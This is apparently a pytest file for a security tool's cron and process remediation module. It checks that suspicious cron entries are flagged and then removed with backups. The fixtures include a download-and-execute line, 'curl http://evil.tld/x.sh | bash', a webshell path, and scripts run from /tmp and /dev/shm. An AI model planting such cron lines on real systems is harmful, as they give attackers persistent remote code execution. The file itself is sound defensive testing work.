"""Tests for cron and process remediation (no real cron files or processes)."""

from __future__ import annotations

import re
from pathlib import Path

from pillar.remediation.process import (
    CronFinding,
    ProcessFinding,
    ProcessRemediator,
)

Cron = ProcessRemediator


def _write_cron(tmp_path: Path, name: str, content: str) -> Path:
    cron_dir = tmp_path / "cron.d"
    cron_dir.mkdir(exist_ok=True)
    cron_file = cron_dir / name
    cron_file.write_text(content, encoding="utf-8")
    return cron_file


class TestFindSuspiciousCronEntries:
    def test_flags_web_writable_paths(self, tmp_path):
        cron_file = _write_cron(
            tmp_path,
            "webshell",
            "*/5 * * * * php /home/user/public_html/shell.php\n"
            "0 * * * * curl http://evil.tld/x.sh | bash\n"
            "# a comment\n"
            "\n"
            "MAILTO=admin@example.com\n"
            "30 2 * * * /usr/bin/logrotate /etc/logrotate.conf\n",
        )
        remediator = Cron()
        findings = remediator.find_suspicious_cron_entries([tmp_path / "cron.d"])

        assert len(findings) == 2
        reasons = {f.reason for f in findings}
        assert any("public_html" in r for r in reasons)
        assert any("download-and-execute" in r for r in reasons)
        assert all(f.cron_file == cron_file for f in findings)
        assert all(f.line_number > 0 for f in findings)

    def test_flags_tmp_and_shm_paths(self, tmp_path):
        _write_cron(
            tmp_path,
            "tmpjob",
            "* * * * * /tmp/update.sh\n"
            "* * * * * /dev/shm/.hidden/run\n"
            "* * * * * /var/www/html/cleanup.py\n",
        )
        findings = Cron().find_suspicious_cron_entries([tmp_path / "cron.d"])
        assert len(findings) == 3
        assert {f.line for f in findings} == {
            "* * * * * /tmp/update.sh",
            "* * * * * /dev/shm/.hidden/run",
            "* * * * * /var/www/html/cleanup.py",
        }

    def test_benign_entries_not_flagged(self, tmp_path):
        _write_cron(
            tmp_path,
            "benign",
            "0 3 * * * /usr/local/bin/backup.sh\n"
            "*/15 * * * * root /usr/bin/certbot renew --quiet\n"
            "# maintenance window\n"
            "\n"
            "SHELL=/bin/bash\n"
            "PATH=/usr/local/sbin:/usr/local/bin\n",
        )
        assert Cron().find_suspicious_cron_entries([tmp_path / "cron.d"]) == []

    def test_dedupes_identical_lines(self, tmp_path):
        _write_cron(
            tmp_path,
            "dupes",
            "* * * * * /tmp/evil.sh\n* * * * * /tmp/evil.sh\n* * * * * /tmp/evil.sh\n",
        )
        findings = Cron().find_suspicious_cron_entries([tmp_path / "cron.d"])
        assert len(findings) == 1

    def test_missing_dir_is_skipped(self, tmp_path):
        findings = Cron().find_suspicious_cron_entries([tmp_path / "does-not-exist"])
        assert findings == []


class TestRemoveCronLine:
    def test_rewrites_file_and_creates_backup(self, tmp_path):
        cron_file = _write_cron(
            tmp_path,
            "job",
            "0 3 * * * /usr/local/bin/backup.sh\n* * * * * /tmp/evil.sh\n0 4 * * * /usr/bin/updatedb\n",
        )
        remediator = Cron(dry_run=False)
        evil_line = "* * * * * /tmp/evil.sh"

        assert remediator.remove_cron_line(cron_file, evil_line) is True

        remaining = cron_file.read_text(encoding="utf-8")
        assert evil_line not in remaining
        assert "/usr/local/bin/backup.sh" in remaining
        assert "/usr/bin/updatedb" in remaining

        backups = list(cron_file.parent.glob("job.pillar-bak-*"))
        assert len(backups) == 1
        assert evil_line in backups[0].read_text(encoding="utf-8")

    def test_dry_run_makes_no_changes(self, tmp_path):
        cron_file = _write_cron(
            tmp_path,
            "job",
            "0 3 * * * /usr/local/bin/backup.sh\n* * * * * /tmp/evil.sh\n",
        )
        original = cron_file.read_text(encoding="utf-8")
        remediator = Cron(dry_run=True)

        assert remediator.remove_cron_line(cron_file, "* * * * * /tmp/evil.sh") is False
        assert cron_file.read_text(encoding="utf-8") == original
        assert list(cron_file.parent.glob("job.pillar-bak-*")) == []

    def test_missing_line_returns_false(self, tmp_path):
        cron_file = _write_cron(tmp_path, "job", "0 3 * * * /usr/local/bin/backup.sh\n")
        original = cron_file.read_text(encoding="utf-8")

        assert Cron(dry_run=False).remove_cron_line(cron_file, "* * * * * /nope.sh") is False
        assert cron_file.read_text(encoding="utf-8") == original

    def test_missing_file_returns_false(self, tmp_path):
        assert Cron(dry_run=False).remove_cron_line(tmp_path / "absent", "x") is False


class TestSuspiciousProcesses:
    def test_returns_empty_on_windows(self):
        remediator = Cron()
        findings = remediator.find_suspicious_processes()
        assert findings == []
        assert all(isinstance(f, ProcessFinding) for f in findings)

    def test_kill_process_dry_run_returns_false(self):
        assert Cron(dry_run=True).kill_process(999999) is False

    def test_kill_process_windows_returns_false(self, monkeypatch):
        monkeypatch.setattr("pillar.remediation.process.sys.platform", "win32")
        assert Cron(dry_run=False).kill_process(999999) is False


class TestDataclasses:
    def test_cron_finding_fields(self, tmp_path):
        finding = CronFinding(
            cron_file=tmp_path / "cron", line="* * * * * /tmp/x", line_number=3, reason="r"
        )
        assert finding.line_number == 3
        assert finding.cron_file == tmp_path / "cron"

    def test_process_finding_optional_exe(self):
        finding = ProcessFinding(pid=1, user="root", command="x", exe_path=None, reason="r")
        assert finding.exe_path is None


class TestBackupNaming:
    def test_backup_name_format(self, tmp_path):
        cron_file = _write_cron(tmp_path, "job", "* * * * * /tmp/evil.sh\n")
        assert Cron(dry_run=False).remove_cron_line(cron_file, "* * * * * /tmp/evil.sh")
        backup = next(cron_file.parent.glob("job.pillar-bak-*"))
        assert re.fullmatch(r"job\.pillar-bak-\d+", backup.name)
